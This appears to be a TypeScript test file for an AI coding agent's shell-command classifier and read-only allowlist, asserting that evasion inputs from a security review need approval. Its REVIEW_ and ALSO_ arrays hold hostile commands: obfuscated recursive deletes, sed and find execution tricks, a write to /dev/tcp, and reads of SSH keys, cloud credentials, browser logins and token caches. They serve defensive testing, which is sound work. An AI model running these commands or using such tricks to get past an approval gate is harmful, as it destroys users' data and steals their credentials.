// The approval gaps' read gate: a command runs without asking as a read only when its classifier rates it read-only
// AND it passes the read gate (read-gate.ts), an allowlist of plain reads inside the agent's workspace. Every input
// a security review ran for real while it was rated read-only is checked here, and so are the ordinary reads that stay.
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, linkSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import os from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import { classifyBash } from "../../src/local-exec/bash-classify";
import { PHONE_COMMANDS } from "../../src/local-exec/phone-gate";
import { evaluate, grantRecipient } from "../../src/local-exec/policy";
import { classifyPowerShell } from "../../src/local-exec/powershell-classify";
import { BASH_READS, POWERSHELL_READS, readGateProblem } from "../../src/local-exec/read-gate";
import { mentionsSensitiveLocation } from "../../src/local-exec/sensitive";
import { commandScope, LOCAL_TOOLS, type ToolContext } from "../../src/local-exec/tools";
import type { Risk, ToolPermission } from "../../src/shared/model";

const wasmDir = process.env.TEST_WASM_DIR!;
const ORDER: Record<Risk, number> = { "read-only": 0, unknown: 1, mutating: 2, dangerous: 3 };
const usesPowerShell = process.platform === "win32" && process.env.WISP_SHELL !== "bash";
const windows = process.platform === "win32";

const workspace = mkdtempSync(join(os.tmpdir(), "readgate-ws-"));
const elsewhere = mkdtempSync(join(os.tmpdir(), "readgate-out-"));
after(() => {
  for (const dir of [workspace, elsewhere]) rmSync(dir, { recursive: true, force: true });
});
mkdirSync(join(workspace, "src"));
for (const [name, text] of [["README.md", "# r\n"], ["src/a.ts", "foo\n"], ["a.txt", "a\n"], ["f", "x\n"], ["notes.md", "n\n"]]) writeFileSync(join(workspace, name), text);
writeFileSync(join(elsewhere, "secret.txt"), "TOPSECRET\n");
writeFileSync(join(elsewhere, "taxes.txt"), "TAXES\n");
// A folder in the workspace that leads out of it.
symlinkSync(elsewhere, join(workspace, "linkdir"), "junction");
const scope = { workspace, cwd: workspace };
const context = { agentId: "a1", cwd: workspace, wasmDir, shells: { ownsLog: () => false }, signal: new AbortController().signal } as unknown as ToolContext;

const rateBash = async (command: string) => (await classifyBash(command, wasmDir, scope)).risk;
const ratePowerShell = (command: string) => classifyPowerShell(command, scope).risk;

// The review's inputs, as it ran them: REVIEW_* are the ones
// it found rated read-only, or aimed at what still was; AGENT_* are the ordinary commands it listed beside them.
const REVIEW_BASH = [
  "sed ':a;e touch s1' f",
  "sed 'b;e touch s2' f",
  "sed -n '$!b;e touch s3' f",
  "sed ':x;w s4' f",
  "printf -v 'a[$(touch p1)]' x",
  "test -v 'a[$(touch p2)]'",
  "[ -v 'a[$(touch p3)]' ]",
  "printf -v HOME %s \"$PWD/h\"; git status",
  "find . -ex''ec touch f1 ';'",
  "find . -name f -de''lete",
  "uniq {payload,target}",
  "xxd -r {hex,bin}",
  "uniq *",
  "sed -n p *",
  "git log -1 --format=tformat:written --outp=out1",
  "git log -1 --format=tformat:written --ou''tput=out2",
  "git grep --op='touch g2;:' x",
  "git status",
  "yarn --version",
  "cat ~/.ss''h/id_ed25519",
  "rg --p''re=sh x",
  "rg --pre\\=sh x",
  "rg \"--pre\"=sh x",
  "rg {--pre=sh,x} y",
  "rg $'--pre=sh' x",
  "rg x *",
  "rg --pre sh x",
  "rg --hostn''ame-bin=x y",
  "sort {-o,out} f",
  "sort --out''put=x f",
  "sort --com''press-program=sh f",
  "sort f -o x",
  "find . -ex''ec id ';'",
  "find . -exe\\c id \\;",
  "find . {-exec,id,\\;}",
  "find . -de''lete",
  "find . -fpr''int x",
  "find . -delete",
  "fd --ex''ec rm",
  "fd {-x,rm}",
  "git log --ou''tput=x",
  "git log \"--output\"=x",
  "git log {--output=x,-1}",
  "git diff --ext''-diff",
  "git show --text''conv HEAD",
  "git grep --op=sh x",
  "git grep --ope=sh x",
  "git grep --open-files=sh x",
  "git grep --o''pen-files-in-pager=sh x",
  "git cat-file --tex HEAD:x",
  "git cat-file --te HEAD:x",
  "man {-P,cat} ls",
  "man ls -P cat",
  "date {-s,1}",
  "tree {-o,x}",
  "yq {-i,.a=1} f.yaml",
  "uniq {a,b}",
  "uniq a*",
  "uniq -- a b",
  "xxd {a,b}",
  "xxd *",
  "xxd -r a b",
  "sed ':a;e id' f",
  "sed -n ':a;e id' f",
  "sed 'b;e id' f",
  "sed 't;e id' f",
  "sed '$!b;e id' f",
  "sed ':x;w out' f",
  "sed 's/a/b/;:l;e id' f",
  "sed -e ':a' -e 'e id' f",
  "sed '1~2e id' f",
  "sed 'y/a/b/;e id' f",
  "sed {-i,s/a/b/} f",
  "sed -s -n p f",
  "sed ':a;N;$!ba;s/\\n/ /g' f",
  "cat <<EOF\n$(touch pwned)\nEOF",
  "cat <<'EOF'\n$(touch pwned)\nEOF",
  "cat <<< $(touch x)",
  "cat <(touch x)",
  "echo `touch x`",
  "echo ${x:?$(touch x)}",
  "ls -la $(touch x)",
  "cat < /dev/tcp/example.com/80",
  "cat f > /dev/tcp/h/80",
  "cat f >| x",
  "cat f 2> err",
  "cat f &> x",
  "ls |& cat",
  "cat f >&2",
  "cat f 1>&2",
  "\\ls",
  "l\\s",
  "'ls'",
  "l''s",
  "/usr/bin/ls",
  "./ls",
  "LS",
  "command rm -rf ~",
  "nice rm -rf ~",
  "timeout 5 rm -rf ~",
  "time rm -rf ~",
  "builtin rm -rf ~",
  "\\rm -rf ~",
  "r''m -rf ~",
  "find ~ -delete",
  "find . -exec rm -rf {} +",
  "export X=1",
  "declare -x X=1",
  "local X=1",
  "readonly X=1",
  "unset X",
  "alias ls=rm",
  "set -o noclobber",
  "shopt -s extglob",
  "trap 'rm x' EXIT",
  "cd /tmp",
  "pushd /tmp",
  "umask 000",
  "f() { rm x; }; f",
  "! rm x",
  "coproc rm x",
  "if true; then rm x; fi",
  "npm ls --prefix=x",
  "npm view x --registry=http://e",
  "npm audit --fix",
  "npm outdated --json",
  "npm list -g",
  "pnpm outdated",
  "yarn info x",
  "pip list",
  "pip --version",
  "cargo version",
  "go version",
  "go version -m x",
  "node --version",
  "python --version",
  "tsc --version",
  "jq -n env",
  "jq -n '$ENV'",
  "jq -L . -n 'import \"x\" as y; 1'",
  "yq -I2 '.a' f",
  "yq --front-matter=process '.a' f",
  "tail -f x",
  "cat /dev/clipboard",
  "printenv",
  "env",
  "env -0",
  "history",
  "type -a ls",
  "command -v ls",
  "bc <<< 1+1",
  "file -m x y",
  "stat --printf=%s x",
  "du --files0-from=x",
  "wc --files0-from=x",
  "ping -c 1 x",
  "nslookup x",
  "dig x",
  "host x",
  "hostname -s",
  "cat ~/.s''sh/i''d_ed25519",
  "cat ~/.s?h/id_*",
  "cat ~/.ssh*/id_ed25519",
  "cat .en?",
  "cat .e''nv",
  "cat .e\\nv",
  "cat {.env,}",
  "cat .env.",
  "cat \".env\"x",
  "cat ~/.a?s/credentials",
  "cat ~/.aws*/cred*",
  "cat terraform.tfstat?",
  "cat *.tfvars",
  "cat x.k''ey",
  "cat secrets.y*ml",
  "cat ~/.kube/conf''ig",
  "cat ~/.docker/config.js?n",
  "f=.env; cat $f",
  "cat $(echo .e)nv",
  "grep -r 'PRIVATE KEY' -A 40 ~",
  "grep -rh . ~/.s*",
  "find ~ -name 'id_*'",
  "head -c 9999 ~/.git-credential?",
  "cat ~/.config/gh/hosts.yml",
  "cat ~/.config/g''h/hosts.yml",
  "cat ~/.npmrc",
  "cat ~/.yarnrc.yml",
  "cat ~/.config/git/credentials",
  "cat ~/.local/share/keyrings/login.keyring",
  "cat ~/.mozilla/firefox/x/logins.json",
  "cat ~/.config/google-chrome/Default/Login\\ Data",
  "cat '/c/Users/u/AppData/Local/Google/Chrome/User Data/Default/Login Data'",
  "cat ~/.bash_history",
  "cat ~/.zsh_history",
  "cat ~/.psql_history",
  "cat ~/.cargo/credentials.toml",
  "cat ~/.gem/credentials",
  "cat ~/.terraform.d/credentials.tfrc.json",
  "cat ~/.vault-token",
  "cat ~/.config/rclone/rclone.conf",
  "cat ~/.m2/settings.xml",
  "cat ~/.gradle/gradle.properties",
  "cat ~/.pip/pip.conf",
  "cat ~/.config/hub",
];

const REVIEW_POWERSHELL = [
  "Write-Output `\"; New-Item -ItemType File m1; `\"",
  "Get-Date # \"\nNew-Item -ItemType File m2\n# \"",
  "Write-Output \"x“; New-Item -ItemType File m4; ”\"",
  "Write-Output 'x‘; New-Item -ItemType File m5; ’'",
  "$ExecutionContext.'InvokeCommand'.'InvokeScript'('New-Item -ItemType File m6')",
  "$ExecutionContext.InvokeCommand.\"InvokeScript\"('New-Item -ItemType File m7')",
  "$ExecutionContext.InvokeCommand.Invoke`Script('New-Item -ItemType File m8')",
  "[IO.StreamWriter]'victim.txt'",
  "Write-Output m9.bat -OutVariable nullx; Write-Output calc >$nullx",
  "git log -1 --format=tformat:written --outp=out3",
  "git status",
  "Get-Content ('~\\.ss'+'h\\id_ed25519')",
  "Write-Output `'; New-Item -ItemType File m1b; `'",
  "Get-Date <# \"#> ; New-Item -ItemType File m3 ; <# \" #>",
  "Write-Output \"a``\"; New-Item -ItemType File m9",
  "[System.IO.StreamWriter]\"victim2.txt\"",
  "$ExecutionContext.InvokeCommand.InvokeScript('x')",
  "[scriptblock]::Create('x')",
  "Get-Clipboard",
  "Get-Content \\\\localhost\\c$\\x",
  "Test-Path \\\\example.com\\share\\x",
  "Resolve-DnsName x.example.com",
  "Test-NetConnection example.com",
  "$r = Remove-Item x",
  "$r = Get-Date",
  "Get-ChildItem $(Set-Content x y)",
  "Get-ChildItem (Remove-Item x)",
  "Get-ChildItem (Set-Content x y)",
  "Get-Date | Tee-Object x",
  "Get-Date | Out-File x",
  "Get-Date > x",
  "Get-Date >> x",
  "Get-Date 2> x",
  "Get-Date *> x",
  "Get-Date 3>x",
  "Get-Date > $null",
  "Get-Date >$nullx",
  "Get-Date -OutVariable x",
  "Get-Content x | Set-Content y",
  "Get-Date | Export-Csv x",
  "Get-ChildItem @p",
  "Get-Help Get-Item -Onl",
  "Get-Help Get-Item –Online",
  "Get-Help -ShowWindow x",
  "Show-ControlPanelItem x",
  "Show-Command",
  "Find-Module x",
  "Get-WmiObject Win32_Process",
  "Get-CimInstance Win32_Process",
  "Get-Credential",
  "Read-Host",
  "ipconfig /all",
  "ipconfig /ALL",
  "ipconfig /release",
  "hostname",
  "hostname x",
  "whoami /all",
  "tasklist /v",
  "findstr /s x *",
  "tree /f",
  "systeminfo /s x",
  "constructor",
  "constructor x",
  "toString x",
  "valueOf",
  "hasOwnProperty x",
  "Remove-Item x -Recu",
  "Remove-Item x -R",
  "Remove-Item -LiteralPath x -Recurse",
  "Remove-Item x -Recurse:$false",
  "Microsoft.PowerShell.Management\\Remove-Item x -Recurse",
  "& (Get-Command Remove-Item) x -Recurse",
  "Get-ChildItem -Recurse | Remove-Item",
  "[IO.Directory]::Delete('x', $true)",
  "cmd /c rd /s /q x",
  "Remove-Item C:\\",
  "Remove-Item ~",
  "Get-Content ('~\\.s'+'sh\\i'+'d_rsa')",
  "gc ~\\.s?h\\id_*",
  "Get-Content ~\\.ssh*\\id_rsa",
  "Get-Content .en?",
  "Get-Content .env.",
  "Get-Content .env::$DATA",
  "Get-Content \"$HOME\\.e`nv\"",
  "Get-ChildItem ~ -Recurse -Filter id_* | Get-Content",
  "Get-ChildItem ~ -Recurse -Force | Select-String 'PRIVATE KEY' -Context 0,30",
  "Get-Content $env:USERPROFILE\\.aws\\credential?",
  "type ~\\.a*s\\credentials",
  "Get-Content ~\\.kube\\conf?g",
  "Get-Content $env:APPDATA\\Microsoft\\Credentials\\x",
  "Get-Content \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"",
  "Get-Content (Join-Path ~ .env)",
  "Get-Content ~\\.config\\gh\\hosts.yml",
  "Get-Content $env:APPDATA\\npm\\etc\\npmrc",
  "Get-Content ~\\AppData\\Roaming\\Code\\User\\globalStorage\\state.vscdb",
  "Get-Content ~\\.git-credentials",
  "Get-Content ~\\.git-credential*",
  "Get-Content (Resolve-Path ~\\.ssh).Path",
  "Get-Content $PROFILE",
  "Get-Content (Get-PSReadLineOption).HistorySavePath",
  "Get-Content $env:APPDATA\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt",
  "Get-Content $env:APPDATA\\gcloud\\credentials.db",
  "Get-Content ~\\.azure\\msal_token_cache.json",
];

const AGENT_BASH = [
  "awk '{print $1}' f",
  "LC_ALL=C sort f",
  "GIT_PAGER=cat git log",
  "PAGER=cat git log -1",
  "TZ=UTC date",
  "NO_COLOR=1 ls",
  "git -C sub status",
  "git -C sub log --oneline",
  "git --no-pager diff",
  "git log --oneline -10",
  "git status --short",
  "git diff --stat HEAD~1",
  "git show --stat HEAD",
  "git branch -vv",
  "git remote -v",
  "git config user.name",
  "git config --get remote.origin.url",
  "git stash list",
  "git worktree list",
  "git ls-remote origin",
  "git rev-parse --abbrev-ref HEAD",
  "git log -p -1",
  "git blame -L 1,5 f",
  "npm run build",
  "npm test",
  "ls -la | head",
  "find . -name '*.ts' | wc -l",
  "grep -rn TODO src",
  "rg -n TODO",
  "sed -n '1,40p' f",
  "head -50 f",
  "tail -n 20 f",
  "wc -l f",
  "cat package.json | jq .scripts",
  "echo $PATH",
  "which node",
  "node -v",
  "python3 -V",
  "less f",
  "more f",
  "env | grep PATH",
  "diff -u a b",
  "tree -L 2 src",
];

const AGENT_POWERSHELL = [
  "(Get-ChildItem -Recurse -File).Count",
  "(Get-Content package.json | ConvertFrom-Json).version",
  "Get-ChildItem | ForEach-Object { $_.FullName }",
  "\"Count: $((Get-ChildItem).Count)\"",
  "[Environment]::GetFolderPath('Desktop')",
  "[System.IO.Path]::GetTempPath()",
  "$PSVersionTable.PSVersion",
  "$env:USERNAME",
  "Get-ChildItem | Select-Object Name, @{n='KB';e={$_.Length/1KB}}",
  "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
  "Get-ChildItem -Recurse | Where-Object { $_.Extension -eq '.ts' }",
  "Get-Content x | Measure-Object -Line",
  "Get-Command node",
  "(Get-Item x).LastWriteTime",
  "Get-Item x | Select-Object LastWriteTime",
  "git log --oneline -5",
  "git --no-pager log",
  "git status --short",
  "npm --version",
  "node --version",
  "Get-ChildItem | Format-Table",
  "Get-ChildItem -Name",
  "Resolve-Path .",
  "Split-Path $PWD -Leaf",
  "Join-Path a b",
  "Get-Date -Format o",
  "Get-ChildItem Env:",
  "Select-String -Path *.ts -Pattern foo",
  "Get-Content x -TotalCount 5",
  "gci | % Name",
  "gci | ? Length -gt 1",
  "1..3",
  "Get-ChildItem -Recurse -Filter *.json | Select-Object FullName",
  "Get-ChildItem | Where-Object Name -Like '*.md'",
  "Get-Content x -Raw | ConvertFrom-Json",
  "Get-FileHash x",
  "Get-Location",
  "Test-Path x -PathType Container",
];

// Inputs the review named besides its files: reads through a link or outside the workspace, the clipboard, prototype names.
const ALSO_BASH = [
  "cat linkdir/secret.txt", "cat linkdir/taxes.txt", `cat ${elsewhere.replace(/\\/g, "/")}/taxes.txt`, "cat C:/Users/x/taxes.txt", "cat ~/.s''sh/i''d_ed25519", "cat .en?", "cat {.env,}",
  "cat /dev/clipboard", "uniq *", "sed -n p *", "git grep --op='touch g2;:' x", "git cat-file --te", "constructor", "toString", "__proto__", "hasOwnProperty", "valueOf",
  "ping -c 1 x", "nslookup x", "dig x", "host x", "cat ../a.txt", "ls ..", "cat src/../../x", "head -n 5 /etc/passwd",
];
const ALSO_POWERSHELL = [
  "Get-Content linkdir\\secret.txt", "Get-ChildItem linkdir", `Get-Content ${elsewhere}\\taxes.txt`, "Test-Path \\\\host\\share", "Get-Content .env.",
  "gci ~ -Recurse -Filter id_* | Get-Content", "__proto__", "toString", "valueOf", "Resolve-DnsName x", "Get-Content ..\\a.txt", "Get-Content -Wait a.txt", "Get-Date -Format o",
];

/** git status alone is in the review's files for a repository whose own config runs a program: git-repository.test.ts runs that case. */
const plainGit = (command: string) => command === "git status";

test("no input the review ran is rated below mutating (bash)", async () => {
  const low: string[] = [];
  for (const command of [...REVIEW_BASH.filter((command) => !plainGit(command)), ...ALSO_BASH]) {
    const risk = await rateBash(command);
    if (ORDER[risk] < ORDER.mutating) low.push(`${JSON.stringify(command)} -> ${risk}`);
  }
  assert.deepEqual(low, []);
});

test("no input the review ran is rated below mutating (PowerShell)", () => {
  // ipconfig /all and hostname alone are in the review's list of natives; they stay reads.
  const reads = new Set(["ipconfig /all", "ipconfig /ALL", "hostname"]);
  const low = [...REVIEW_POWERSHELL.filter((command) => !plainGit(command) && !reads.has(command)), ...ALSO_POWERSHELL]
    .map((command) => [command, ratePowerShell(command)] as const)
    .filter(([, risk]) => ORDER[risk] < ORDER.mutating)
    .map(([command, risk]) => `${JSON.stringify(command)} -> ${risk}`);
  assert.deepEqual(low, []);
  for (const command of reads) assert.equal(ratePowerShell(command), "read-only", command);
});

test("the review's inputs ask through a real run_shell plan in this computer's shell", async () => {
  const list = usesPowerShell ? [...REVIEW_POWERSHELL, ...ALSO_POWERSHELL] : [...REVIEW_BASH, ...ALSO_BASH];
  const allowed: string[] = [];
  for (const command of list.filter((command) => !plainGit(command) && !/^(ipconfig \/all|hostname)$/i.test(command))) {
    const plan = await LOCAL_TOOLS.run_shell.plan({ command }, context);
    if (evaluate({ permissionId: "shell", ...plan, workspace }, {}, []).decision === "allow") allowed.push(command);
  }
  assert.deepEqual(allowed, []);
});

/** The plain reads an agent runs most, which stay read-only (paths as each shell writes them). */
const ORDINARY_BASH = [
  "ls", "ls -la src", "cat README.md", "head -n 20 src/a.ts", "wc -l src/a.ts", "grep -rn foo src", "rg foo src", "find . -name '*.ts'",
  "git status", "git log --oneline -n 5", "git diff", "git diff --stat", "git show HEAD", "git branch", "cat a.txt | wc -l",
];
const ORDINARY_POWERSHELL = [
  "Get-ChildItem", "Get-ChildItem src", "Get-Content README.md", "Select-String -Pattern foo -Path src\\a.ts", "Test-Path src", "git status",
];

test("the ordinary reads stay read-only, and run without asking", async () => {
  for (const command of ORDINARY_BASH) assert.equal(await rateBash(command), "read-only", `bash ${command}: ${(await classifyBash(command, wasmDir, scope)).reasons.join("; ")}`);
  for (const command of ORDINARY_POWERSHELL) assert.equal(ratePowerShell(command), "read-only", `PowerShell ${command}: ${classifyPowerShell(command, scope).reasons.join("; ")}`);
  // A leading LC_ALL, TZ or NO_COLOR with a plain value is rated as the command it prefixes, so these stay reads.
  for (const command of ["LC_ALL=C sort a.txt", "TZ=UTC date", "NO_COLOR=1 ls"]) assert.equal(await rateBash(command), "read-only", command);
  for (const command of usesPowerShell ? ORDINARY_POWERSHELL : ORDINARY_BASH) {
    const plan = await LOCAL_TOOLS.run_shell.plan({ command }, context);
    assert.equal(evaluate({ permissionId: "shell", ...plan, workspace }, {}, []).decision, "allow", `${command}: ${plan.reasons.join("; ")}`);
  }
});

test("the read gate's checks, each on its own", async () => {
  const bashCases: Array<[string, boolean]> = [
    // Text: printable ASCII only, none of the characters a shell gives a meaning to, no backslash in bash.
    ["cat a.txt", true], ["cat a.txt\tREADME.md", true], ["cat $HOME/a.txt", false], ["cat `x`", false], ["cat a.txt # c", false], ["cat {a,b}", false],
    ["cat a[1].txt", false], ["cat a.txt > b", false], ["cat < a.txt", false], ["cat a.txt &", false], ["cat !1", false], ["cat ~/a", false], ["cat a\\.txt", false],
    ["cat a.txt\u00a0", false], ["cat caf\u00e9.txt", false], ["cat a.txt\\\nb", false],
    // Words: plain or one whole quoted literal; joined quotes fail.
    ["cat 'a.txt'", true], ["cat \"a.txt\"", true], ["cat 'a'.txt", false], ["cat a''.txt", false], ["cat ''", false],
    // Shape: | && ; and line breaks join parts, each checked; || and a lone & don't.
    ["cat a.txt | wc -l", true], ["ls && cat a.txt", true], ["ls; pwd", true], ["ls\npwd", true], ["ls || pwd", false], ["ls | sh", false],
    // Assignments: only the listed ones before a command, with a plain value.
    ["LC_ALL=C sort a.txt", true], ["TZ=UTC date", true], ["NO_COLOR=1 ls", true], ["FOO=1 ls", false], ["PATH=. ls", false], ["LC_ALL=C", false], ["GIT_PAGER=cat git log", false],
    // Programs: exact names from the table, by a Map; no path; flags written in full from the entry.
    ["LS", false], ["./ls", false], ["/bin/ls", false], ["ls -l", true], ["ls -R", false], ["ls -lR", false], ["ls --all", false], ["ls -- a.txt", false],
    ["head -n 5 a.txt", true], ["head -5 a.txt", true], ["head -n x a.txt", false], ["head --lines=5 a.txt", false], ["tail -f a.txt", false],
    ["grep foo a.txt", true], ["grep -f a.txt b", false], ["grep -R foo src", false], ["grep --include=x foo", false], ["rg --pre=sh x", false], ["rg -L x", false], ["rg -z x", false],
    ["find . -name x", true], ["find src -type f -name x -print", true], ["find . -exec x", false], ["find . -delete", false], ["find -L .", false], ["find . -newer a.txt", true], ["find . -newer ../x", false],
    ["sort a.txt", true], ["sort -o x a.txt", false], ["sort -T . a.txt", false], ["sort --files0-from=x", false], ["uniq -c a.txt", true], ["uniq a.txt b", false],
    ["tr a b", true], ["diff a.txt f", true], ["diff a.txt", false], ["tree -L 2 src", true], ["tree -o x", false], ["date", true], ["date +%s", true], ["date +%Y", true], ["date -s 1", false],
    ["echo hi", true], ["printf x", true], ["printf -v x y", false], ["hostname", true], ["hostname -s", false], ["which node", true], ["pwd", true], ["true", true],
    // sed and jq only in their narrow forms: sed -n Np, and jq with a path filter, each of one file.
    ["sed -n 1p a.txt", true], ["sed 1p a.txt", false], ["awk 1 a.txt", false], ["xxd a.txt", false], ["jq . a.txt", true], ["jq -n env", false], ["env", false], ["xargs", false], ["npm ls", false], ["yarn --version", false],
    ["less a.txt", false], ["more a.txt", false], ["man ls", false], ["test -f a.txt", false], ["[ -f a.txt ]", false], ["ping x", false], ["nslookup x", false],
    // Paths: relative, no "..", no leading "-", no ":", inside the workspace through links, no credential store; a glob only after a literal folder.
    ["cat src/a.ts", true], ["cat ./src/a.ts", true], ["cat src/../a.txt", false], ["cat /etc/hosts", false], ["cat C:/x", false], ["cat linkdir/secret.txt", false],
    ["cat .env", false], ["cat src/*.ts", true], ["cat *", false], ["cat *.ts", false], ["cat linkdir/*.txt", false], ["cat src/*/a.ts", false], ["ls missing/folder", true],
    // git: the subcommand table, no option before it but --no-pager.
    ["git status -s", true], ["git --no-pager log", true], ["git -C src status", false], ["git log --format=oneline", true], ["git log --format=%H", false], ["git log --pretty=fuller -n 3", true],
    ["git log -p", false], ["git diff --cached --stat", true], ["git diff --no-index a b", false], ["git show HEAD:src/a.ts", true], ["git show HEAD:../x", false],
    ["git branch -vv", true], ["git branch new", false], ["git remote -v", true], ["git remote show -n origin", true], ["git remote show origin", false], ["git stash list", true],
    ["git stash", false], ["git tag", true], ["git tag -l", true], ["git tag v1", false], ["git shortlog -sn", true], ["git shortlog", false], ["git rev-parse --abbrev-ref HEAD", true],
    ["git ls-files", true], ["git ls-files -o", false], ["git blame src/a.ts", true], ["git describe --tags", true], ["git config user.name", false], ["git grep x", false], ["git cat-file -p HEAD", false],
  ];
  const wrong: string[] = [];
  for (const [command, passes] of bashCases) {
    const problem = readGateProblem("bash", command, scope);
    if ((problem == null) !== passes) wrong.push(`bash ${JSON.stringify(command)}: ${problem ?? "passes"}`);
  }
  const powershellCases: Array<[string, boolean]> = [
    ["Get-ChildItem", true], ["gci -Force", true], ["Get-ChildItem -Recurse", false], ["Get-ChildItem -Filter *.ts", true], ["Get-ChildItem -Include x", false], ["dir src", true],
    ["Get-Content README.md", true], ["gc README.md -TotalCount 5", true], ["Get-Content a.txt -Wait", false], ["Get-Content a.txt -Stream x", false], ["Get-Content -Encoding utf8 a.txt", false],
    ["Select-String -Pattern foo -Path src\\a.ts", true], ["Select-String foo src\\a.ts", true], ["sls foo -Path *.ts", false], ["Select-String -Pattern foo -Path src\\*.ts", true],
    ["Test-Path src", true], ["Test-Path \\\\host\\share", false], ["Test-Path C:\\x", false], ["Get-Item a.txt", true], ["Get-Location", true], ["Get-Date", true], ["Get-Date -Format o", false],
    ["Get-ChildItem | Measure-Object", true], ["Get-Content a.txt | Measure-Object -Line", true], ["Get-ChildItem | Select-Object -First 5", true], ["Get-ChildItem | Select-Object Name, Length", true],
    ["Get-ChildItem | Select-Object -ExpandProperty Name", false], ["Get-ChildItem | Sort-Object Length -Descending", true], ["Get-ChildItem | Sort-Object -Property Name", true], ["Get-ChildItem | Format-Table Name", true],
    ["Get-ChildItem | Format-List", true], ["Write-Output hi", true], ["Write-Output hi -OutVariable x", false], ["Resolve-Path src", true], ["Split-Path src\\a.ts -Leaf", true], ["Join-Path src a.ts", true],
    ["Get-ChildItem | Where-Object Length -gt 1", true], ["Get-ChildItem | Where-Object Name -like 'a*'", true], ["Get-ChildItem | Where-Object { $_.Length }", false], ["Get-ChildItem | ? Length -gt 1", true],
    ["Get-ChildItem | Where-Object Length -in 1", false], ["ipconfig", true], ["ipconfig /all", true], ["ipconfig /release", false], ["whoami", true], ["whoami /all", false], ["hostname", true], ["hostname x", false],
    ["Get-Clipboard", false], ["Get-Process", false], ["Get-Help Get-Item", false], ["Get-ChildItem Env:", false], ["Get-Content 1kb", false], ["Get-Content '1kb'", true],
    ["git status", true], ["git log --oneline -n 5", true], ["git -c x=y log", false], ["Get-ChildItem && git status", true], ["Get-ChildItem || git status", false],
    ["Get-ChildItem `\n; New-Item x", false], ["Get-Date # x", false], ["Get-ChildItem \u2013Force", false],
  ];
  for (const [command, passes] of powershellCases) {
    const problem = readGateProblem("powershell", command, scope);
    if ((problem == null) !== passes) wrong.push(`PowerShell ${JSON.stringify(command)}: ${problem ?? "passes"}`);
  }
  assert.deepEqual(wrong, []);
  // Nothing passes without a workspace to check against, or when it runs outside it.
  assert.notEqual(readGateProblem("bash", "ls", null), null);
  assert.notEqual(readGateProblem("bash", "ls", { workspace, cwd: elsewhere }), null);
  assert.notEqual(readGateProblem("bash", "ls", { workspace, cwd: join(workspace, "linkdir") }), null);
  assert.equal((await classifyBash("ls", wasmDir)).risk, "mutating", "no scope");
  assert.equal(classifyPowerShell("Get-ChildItem").risk, "mutating", "no scope");
});

test("the phone's commands are a subset of the read table, and checked by the same words and paths", async () => {
  for (const shell of ["bash", "powershell"] as const) {
    const table = shell === "bash" ? BASH_READS : POWERSHELL_READS;
    for (const entry of PHONE_COMMANDS[shell].filter((command) => command.paths === "read")) {
      for (const name of entry.names) {
        const read = table.get(name);
        assert.ok(read != null, `${shell} ${name} is in the read table`);
        for (const flag of [...entry.switches, ...Object.keys(entry.values)]) {
          assert.ok(read.switches?.includes(flag) || read.values?.some(([value]) => value === flag), `${shell} ${name} ${flag} is in the read table`);
        }
      }
    }
  }
  // A read a phone is offered is a read here too; one a phone isn't offered because of its path isn't either.
  for (const command of ["ls -la", "cat README.md", "head -n 5 src/a.ts", "wc -l a.txt"]) {
    const verdict = await classifyBash(command, wasmDir, scope);
    assert.equal(verdict.opaque, false, command);
    assert.equal(verdict.risk, "read-only", command);
  }
  for (const command of ["Get-ChildItem -Force", "Get-Content README.md -Raw", "Test-Path src"]) {
    const verdict = classifyPowerShell(command, scope);
    assert.equal(verdict.opaque, false, command);
    assert.equal(verdict.risk, "read-only", command);
  }
  for (const command of ["cat linkdir/secret.txt", "cat ../x"]) assert.equal((await classifyBash(command, wasmDir, scope)).opaque, true, command);
});

test("prototype names never throw and are never read-only, as a program or a subcommand", async () => {
  for (const name of ["constructor", "toString", "__proto__", "hasOwnProperty", "valueOf"]) {
    for (const command of [name, `${name} x`, `git ${name}`, `npm ${name}`, `pnpm ${name}`, `yarn ${name}`, `ls | ${name}`]) {
      const bash = await classifyBash(command, wasmDir, scope);
      const powershell = classifyPowerShell(command, scope);
      assert.notEqual(bash.risk, "read-only", `bash ${command}`);
      assert.notEqual(powershell.risk, "read-only", `PowerShell ${command}`);
      assert.equal(readGateProblem("bash", command, scope) != null, true, `gate bash ${command}`);
      assert.equal(readGateProblem("powershell", command, scope) != null, true, `gate PowerShell ${command}`);
    }
  }
});

test("a recursive delete stays dangerous whatever quotes, escapes or wrappers it is written with", async () => {
  for (const command of ["rm -r''f ~", "r''m -rf ~", "\\rm -rf ~", "\"rm\" -rf ~", "rm '-rf' ~", "rm -\"r\"f build", "command rm -rf ~", "builtin rm -rf ~", "nice rm -rf ~", "nice -n 5 rm -rf ~",
    "timeout 5 rm -rf ~", "nohup rm -rf ~", "time rm -rf ~"]) {
    const verdict = await classifyBash(command, wasmDir, scope);
    assert.equal(verdict.risk, "dangerous", `${command}: ${verdict.reasons.join("; ")}`);
  }
});

test("PowerShell with a backtick, a comment or a character outside ASCII is never trusted as split", async () => {
  for (const command of REVIEW_POWERSHELL.filter((command) => /[`#]|[^\x00-\x7e]/.test(command)).concat(["Get-ChildItem # x", "Get-ChildItem `\n| Remove-Item x -Recurse", "Get-ChildItem \u2013Force"])) {
    const verdict = classifyPowerShell(command, scope);
    assert.ok(ORDER[verdict.risk] >= ORDER.mutating, `${JSON.stringify(command)} -> ${verdict.risk}`);
    assert.equal(verdict.opaque, true, command);
    assert.equal(commandScope(command, verdict.commands, "powershell"), `exact:${command}`, command);
  }
  // A redirect to a variable named like $null writes a file; $null itself doesn't.
  assert.ok(classifyPowerShell("Write-Output calc >$nullx", scope).reasons.includes("redirects output to a file"));
  assert.ok(classifyPowerShell("Get-Date >$null_file", scope).reasons.includes("redirects output to a file"));
  assert.ok(!classifyPowerShell("Get-Date > $null", scope).reasons.includes("redirects output to a file"));
  assert.ok(!classifyPowerShell("Get-Date 2>$null", scope).reasons.includes("redirects output to a file"));
});

test("an always grant covers one program only when the command starts with its plain name", async () => {
  // In PowerShell, through the real plan: a grant offered for an assignment is the exact command, so it covers nothing else.
  if (usesPowerShell) {
    const first = await LOCAL_TOOLS.run_shell.plan({ command: "$r = New-Item -ItemType Directory build" }, context);
